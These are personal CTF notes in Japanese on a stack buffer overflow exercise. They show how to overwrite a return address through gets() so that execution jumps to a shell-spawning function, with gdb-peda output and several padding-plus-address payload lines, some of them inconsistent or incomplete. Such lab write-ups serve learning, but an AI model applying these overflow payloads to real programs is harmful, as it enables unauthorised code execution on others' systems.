

# リターンアドレスの書き換え
gets()を介して、リターンアドレスを書き換える問題。
シェルを呼び出す関数（grab_ledge()）が定義されているので、リターンアドレスをその関数にしたい。


```
gdb-peda$ pdisass grab_ledge
Dump of assembler code for function grab_ledge:
   0x00000000004011b6 <+0>:     endbr64 
   0x00000000004011ba <+4>:     push   rbp
```
grab_ledge()の先頭アドレスは0x00000000004011b6とわかる。


```abcdefghijklmnopqrstuvwxyz0123456789```を標準入力して、何バイトからリターンアドレスを書けばよいか見つける。

下記図のSaved Frame pointerは、レジスタでいうところのRBPに当たる。
つまり、RBPレジスタの次のレジスタに呼び出したい関数のリターンアドレスを書き換えればよい。

![[Pasted image 20220410163809.png]]
[引用元：A painter and a black cat](https://raintrees.net/projects/a-painter-and-a-black-cat/wiki/CTF_Pwn#vDSO-%E4%BB%AE%E6%83%B3-ELF-%E5%8B%95%E7%9A%84%E5%85%B1%E6%9C%89%E3%82%AA%E3%83%96%E3%82%B8%E3%82%A7%E3%82%AF%E3%83%88%E3%81%AE%E6%A6%82%E8%A6%81)


```
$ run <<< $(echo -ne "abcdefghijklmnopqrstuvwxyz0123456789"
```
$ run <<< $(echo -ne "123456789012ertyuzzz\xb7\x11\x40\x00\x00\x00\x00\x00")

run <<< $(echo -ne "abcdefghijkl\xb7\x11\x40\x00\x00\x00\x00\x00")

$( python -c "print 'A'*24 + '\x67\x07\x40\x00\x00\x00\x00\x00'")
AAAAAAAAAAAAAAAAAAAAAAAA\x90\xc1\xd0\xb7*\x7f\x00\x00P\xa8\xfa\x96\xfe\x7f\x00\x00\xb7\x11@\x00\x00\x00\x00\x00


